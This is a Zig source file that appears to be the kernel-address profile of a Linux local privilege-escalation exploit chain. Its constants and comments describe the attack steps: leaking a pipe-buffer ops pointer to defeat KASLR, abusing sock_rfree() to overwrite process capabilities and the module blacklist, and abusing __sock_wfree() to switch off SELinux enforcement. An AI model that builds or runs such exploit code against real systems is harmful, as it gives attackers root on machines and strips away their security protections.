//! Target-kernel symbol addresses live in the auto-generated
//! `kernel_addrs.zig` (parsed from `kernel/syms.txt` by
//! `tools/gen_kernel_addrs.py`).  Re-exported here so the chain has one
//! profile import; do not hard-code kernel addresses in this file.

const addrs = @import("kernel_addrs.zig");

/// Link-time kernel image base (`_text`).
pub const KERNEL_BASE: u64 = addrs.KERNEL_BASE;
/// `.data` `anon_pipe_buf_ops`; pipe_buffer[2].ops leaks this + KASLR slide.
pub const ANON_PIPE_BUF_OPS: u64 = addrs.ANON_PIPE_BUF_OPS;
/// sock_rfree() used for the cap_effective / module_blacklist writes.
pub const SOCK_RFREE: u64 = addrs.SOCK_RFREE;
/// __sock_wfree() used for the SELinux enforcing write.
pub const SOCK_WFREE_CLR: u64 = addrs.SOCK_WFREE_CLR;
/// selinux_state.enforcing is at selinux_state - 0x17c (sk_wmem_alloc).
pub const SELINUX_STATE: u64 = addrs.SELINUX_STATE;
